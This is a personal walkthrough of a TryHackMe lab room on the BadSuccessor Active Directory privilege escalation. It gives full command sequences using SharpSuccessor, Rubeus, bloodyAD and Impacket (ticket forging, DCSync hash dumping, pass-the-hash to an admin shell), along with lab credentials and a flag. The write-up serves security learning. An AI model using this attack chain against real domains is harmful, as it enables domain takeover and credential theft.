# TryHackMe- AD: Bad Successor room Walkthrough
So I did this room a few days ago, and decided to do a writeup of it.

## Task 1 Introduction
So as an introduction we are given a simple explanation of the BadSuccessor attack: allows a user who can control a dMSA (delegated Managed Service Account) object to achieve domain admin access.

* You can think of a dMSA as a self-updating computer account for background programs in Windows

_Let’s explore the BadSuccessor attack._

**No answer needed**

## Task 2 Starting the network

<img width="1400" height="651" alt="image" src="https://github.com/user-attachments/assets/4478a256-0c1f-41d1-85d8-579d3da10a65" />

Press the start button in the network diagram at the top of the page.

Then give it time to load. After it has loaded press the Start Attack Box button at the top.

In the attack box terminal run

```
route
```

and make sure the output includes the {ip address} subnet is in the command output. If it is, your machine should be able to communicate with the target network.

<img width="1400" height="806" alt="image" src="https://github.com/user-attachments/assets/1ed3a9c1-653b-41f5-afb7-958b03855cd0" />

_I have confirmed that my network is working correctly._

**No answer needed**

## Task 3 Technical Background

A explanation here:

A Managed Service Account (MSA) is basically an account that runs Windows services, applications, or scheduled tasks while letting Windows automatically manage its password.

* Standalone Managed Service Account (sMSA): for single servers, cannot update old service accounts easily
* Group Managed Service Account (gMSA): for many servers, also cannot update old service accounts easily
* Delegated Managed Service Account(dMSA): lets an admin upgrade old, unsafe accounts and lock them to a specific server

_“The BadSuccessor attack can be carried out if the user controls a dMSA object. Starting from the ability to control a dMSA object, the attacker can succeed the domain admin. In other words, two possible starting scenarios are: The attacker gains control over an existing dMSA object, or an attacker manages to create a new dMSA.”_

_Which version of MS Windows introduced dMSA?_

**Windows Server 2025**

## Task 4 Reconnaissance

In the attack box, open Remmina in the Internet group in the Applications menu.

<img width="1400" height="1535" alt="image" src="https://github.com/user-attachments/assets/a00e8baa-61af-4d5e-b2a4-f889c3f2d5e8" />

Then, connect over RDP:

<img width="1200" height="884" alt="image" src="https://github.com/user-attachments/assets/1329f6a7-d267-41ac-91f3-cdc7d709d408" />
Accept the certificate and enter authentication credentials, as shown below:

* Username: `tbyte`

* Password: `P@SSw0rd345`

* Domain: `tryhackme.local`

We see something like this:

<img width="1400" height="1534" alt="image" src="https://github.com/user-attachments/assets/de603134-d809-4c8f-8d53-105bc9906cab" />

* A tip: see the two blue buttons above? Originally the screen is very small and not easy to use. After pressing these two buttons the view gets adjusted.
  
After that open Windows Powershell:

1 Run

```
cd \PoC
```

(the scripts and tools “Terry” prepared are here)

2 In the correct directory:

```
.\Get-BadSuccessorOUPermissions.ps1
```
to identify accounts that can create dMSA in their organization units (OUs).

This shows the following ouput:
<img width="1400" height="528" alt="image" src="https://github.com/user-attachments/assets/f40016fe-b89e-4366-aacc-fc3f13bf0d08" />

_What is the username of the third account?_

As we can clearly see from the output above, **ditall** is the answer.

## Task 5 Exploitation Using Windows

_“Exploitation can be initiated manually by creating a dMSA in an OU that the user has write access to and then by modifying the dMSA object attribute to mimic a successful migration. Once these two steps are completed, getting a Ticket Granting Ticket (TGT) and proceeding to get credentials would be possible. You can refer to the original post for more details; however, in this task, it is more convenient to use a script or a program to do the manual steps for us.”_

In this case, SharpSuccessor and Rubeus.

Use SharpSuccessor first: still in the \PoC\ directory run:

```
.\SharpSuccessor.exe add /path:"ou=LabOU,dc=tryhackme,dc=local" /account:tbyte /name:pentest_dmsa /impersonate:Administrator
```

You should see something like this

<img width="1400" height="701" alt="image" src="https://github.com/user-attachments/assets/3f0694cc-e077-4347-aa0b-fb30eb4a3dff" />

Then Rubeus:

```
.\Rubeus.exe tgtdeleg /nowrap
```

* `tgtdeleg`: asks the system to impersonate the current user and export their TGT directly from memory via a legitimate API call
* `nowrap`: outputs the result (typically base64) in a single line

We see the output:

<img width="1400" height="1271" alt="image" src="https://github.com/user-attachments/assets/a2ba9c68-0f56-4294-8c1c-9bc607592334" />

Then we run

```
.\Rubeus.exe asktgs /targetuser:pentest_dmsa$ /service:krbtgt/tryhackme.local /opsec /dmsa /nowrap /ptt /ticket:{yourticket}
```

* `/targetuser:pentest_dmsa$` is the account we are impersonating- the account we created earlier using SharpSuccessor._($ tells windows that this is a computer/service account)_
  
* `/service:krbtgt/tryhackme.local` tells Rubeus to target **krbtgt** (a service that creates TGTs or as I prefer to visualise it, passes) for the tryhackme.local network
  
* `/opsec` tells Rubeus to perform safety checks and avoid overly noisy behaviour.
  
* `/dmsa` stands for **Device Management Service Account** context. It tells Rubeus you’re dealing with a computer account ticket and that it should follow Kerberos (the security system that Windows uses to hand out tickets)protocol paths accordingly.
  
* `/ptt`stands for pass-the-ticket. Once Rubeus forges or receives the TGS, it will immediately be injected into the current session, making it available for use; there is no need to save and replay.
  
* `/ticket:` is your base64-encoded TGT that you got from running Rubeus earlier. You’re feeding it to Rubeus so it can use it to request the new TGS on behalf of the target user.
  
I got an output like this:

<img width="1380" height="1438" alt="image" src="https://github.com/user-attachments/assets/9aeb6157-8129-4078-b39c-104ad4f903bd" />

After that we run:

```
.\Rubeus.exe asktgs /user:pentest_dmsa$ /service:cifs/DC-LAB2025-01.tryhackme.local /opsec /dmsa /nowrap /ptt /ticket:{second_ticket}
```

with the new ticket we got from the last command.

* `/user:pentest_dmsa$` specifies the user you are impersonating. In this case, it is the computer account that we created earlier.
  
* `/service:cifs/DC-LAB2025-01.tryhackme.local` is the SPN for the SMB/CIFS service on the target system. You’re telling Rubeus exactly where you want access and for which service.
  
We get an output like this:

<img width="1400" height="993" alt="image" src="https://github.com/user-attachments/assets/87dfca8e-5a91-4c78-8a3a-e9c369b32f0e" />

Yes, with another ticket. _With the ticket in memory, let’s attempt to check the Domain Admin’s desktop on the domain controller, `DC-LAB2025-01`. Successful exploitation should return a result similar to the one below._

We run:

```
dir \\DC-LAB2025-01.tryhackme.local\c$\Users\Administrator\Desktop\
```

<img width="1152" height="272" alt="image" src="https://github.com/user-attachments/assets/fb7db266-969c-490c-9733-1b8f86173cd6" />

Then:

```
cat \\DC-LAB2025-01.tryhackme.local\c$\Users\Administrator\Desktop\flag.txt
```

<img width="1362" height="372" alt="image" src="https://github.com/user-attachments/assets/e02354bf-a2bf-4f46-bd3f-7ddab2c813a0" />

_What is the flag on the Administrator’s Desktop?_

**THM{Successors_Unplanned_Upgrade}**

## Task 6 Exploitation Using Linux

Apparently: _We can also perform the same exploitation steps from a Linux machine such as Kali using the newest version (2.1.18) of bloodyAD and the Impacket toolset._

So let’s try it! To be honest there is no answer required in the end so you can skip it if you want, but it’s pretty fun and informative.

_“In order to get **bloodyAD** setup on the AttackBox, we are going to utilise uv by astral-sh. It allows for the installation of python packages on different virtual environments.”_

```
curl -LsSf https://astral.sh/uv/install.sh | sh
```

<img width="1400" height="693" alt="image" src="https://github.com/user-attachments/assets/10049555-92f0-416d-9f88-ef46ef246b41" />

And then we have to _“add $HOME/.local/bin to your PATH”_:

```
export PATH=$HOME/.local/bin:$PATH
```

Then we install BloodyAD using uv:

* Important reminder: this exploit is version-specific, and the vulnerability has been patched, and using the original command mentioned in the room:

```
uv tool install --python 3.13 git+https://github.com/CravateRouge/bloodyAD
```

triggers an error in further steps.

That is why we will use the specific 2.1.18 version this task was written for, with the command underneath:

```
uv tool install --python 3.13 'bloodyAD==2.1.18'
```

And then:

```
echo '10.211.101.10 DC-LAB2025-01.tryhackme.local DC-LAB2025-01 tryhackme.local' >> /etc/hosts
```

to make sure we can “properly communicate with the domain controller”.

After that we have to _“confirm if we have any of the permissions mentioned in task 4.”_

```
bloodyAD -d tryhackme.local -u tbyte -p 'P@SSw0rd345' \
  --host DC-LAB2025-01.tryhackme.local get writable --otype OU --detail
```

* The `\` lets you split a long command across multiple lines.

* `--otype OU` restricts the output to only organisational units objects
  
* We specify the domain with the `-d flag
  
* We use `-u` and `-p` to specify the credentials used
  
* The `--host` flag is used to specify the fully qualified domain name(FQDN) of the domain controller
  
* The `get writable --detail` flag is used to find any writable attributes for the user we are authenticating as
  
This is the output I got:

<img width="790" height="166" alt="image" src="https://github.com/user-attachments/assets/4573b96f-06fc-4278-9ff5-f7e36220007f" />

You should look for the dSa: CREATE_CHILD permission. (For me it appeared somewhere near the end of the output)

Then, we create the dMSA object with the following command

```
bloodyAD -d tryhackme.local -u tbyte -p 'P@SSw0rd345' \
  --host DC-LAB2025-01.tryhackme.local add badSuccessor pentest4_dmsa
```
* The `add badSuccessor pentest4_dmsa` options will utilize the BadSuccessor attack to create the dMSA object called **pentest4_dmsa** (note the change in my dmSA object name)

If you get an error like `ENTRY_ALREADY_EXISTS`, try to change the name of the dmSa object.

Your output should show something like this:

<img width="1400" height="872" alt="image" src="https://github.com/user-attachments/assets/d0ae236c-f1de-428e-b80f-5487f24b715d" />

Then we have to know our specific ccache file name:

```
ls -l *.ccache
```

With an output like:

<img width="1376" height="84" alt="image" src="https://github.com/user-attachments/assets/bc8435ff-ca50-47d9-96a0-66af0db8bb9d" />

Now we know the specific name, we can _“save the ccache file to the KRB5CCNAME environmental variable so that we can request a service ticket using the getST.py Impacket class using the following commands:”_

```
export KRB5CCNAME=$PWD/{the_name_you_got_just_now}
```

For your reference, in my case `{the_name_you_got_just_now}` was `pentest4_dmsa_lZ.ccache`

Then, run

```
python3 /opt/impacket/examples/getST.py -dc-ip 10.211.101.10 \
  -spn 'cifs/DC-LAB2025-01.tryhackme.local' \
  'tryhackme.local/{your_dmSa_object_name}$' -k -no-pass
```

Again for your reference, in my case `{your_dmSa_object_name}` was `pentest4_dmsa`

The output looks like this:


<img width="1400" height="284" alt="image" src="https://github.com/user-attachments/assets/c833e5b0-2a35-440f-ac09-cf4f5208b222" />


Notice the name after `[*] Saving ticket in…` ->

---

_“We have request a new service ticket and saved the Kerberos credentials under a new ccache file. We can now perform a DCSync attack using the secretsdump.py Impacket class. This will extract all of the domain NTLM hashes:”_

Then we export the exact file we got above (after `[*] Saving ticket in…`):

```
export KRB5CCNAME="$PWD/pentest4_dmsa\$@cifs_DC-LAB2025-01.tryhackme.local@TRYHACKME.LOCAL.ccache"
```

* Just going to put my command here, remember to modify the name after KRB5CCNAME to the same one you got after `[*] Saving ticket in….`

Then we run

```
python3 /opt/impacket/examples/secretsdump.py -k -no-pass -dc-ip 10.211.101.10 \
  -just-dc-user Administrator \
  'pentest4_dmsa$'@DC-LAB2025-01.tryhackme.local
```

* You might have noticed the additional `-just-dc-user Administrator` line I added. It limits output to Administrator only while the original command dumps all domain hashes
  
We have an output like this:


<img width="1400" height="735" alt="image" src="https://github.com/user-attachments/assets/8a6c8b78-4dc3-41d8-a3d8-1d63d2dc4b94" />

Notice the last line — we got the hash. _“We can now use the wmiexec.py Impacket class for a pass-the-hashattack to log in as the Administrator with the following command:”_

```
python3 /opt/impacket/examples/wmiexec.py \
  'tryhackme.local/administrator@10.211.101.10' \
  -hashes :984f755c74dda5d1ec46091043976fec
```

I used my own example after `-hashes :` too for this command, modify it.

The output I got:

<img width="1400" height="305" alt="image" src="https://github.com/user-attachments/assets/3cd1d38c-c931-4dd0-ac87-fbd9b1ced1b0" />

And there’s a shell!
Run

```
whoami
```

<img width="630" height="106" alt="image" src="https://github.com/user-attachments/assets/28f6f36a-1247-45d5-993e-c3693a6f43dc" />

to confirm administrator access. AND DONE!

_I love Linux!_

**No answer needed**

## Task 7 Mitigation and Conclusion

Microsoft patched BadSuccessor in August 2025 (CVE-2025-53779), so the one-way dMSA link no longer works on updated DCs — the KDC now requires a bidirectional link. (In this room, using the 2.1.18 version of bloodyAD made the attack path work.) The room stated that _“the basic mitigation is identifying accounts with the ability to create dMSA objects and restricting this permission to trusted administrators.”_

_To explore other recent vulnerabilities, we recommend you check the Recent Threats module._

**No answer needed.**

---
Well then that’s all for this week. To be honest it was quite challenging, mainly because of all the version mismatches and I’m quite unfamiliar with AD. But thanks for reading till the end and if you found this helpful, please leave a star. Bye!

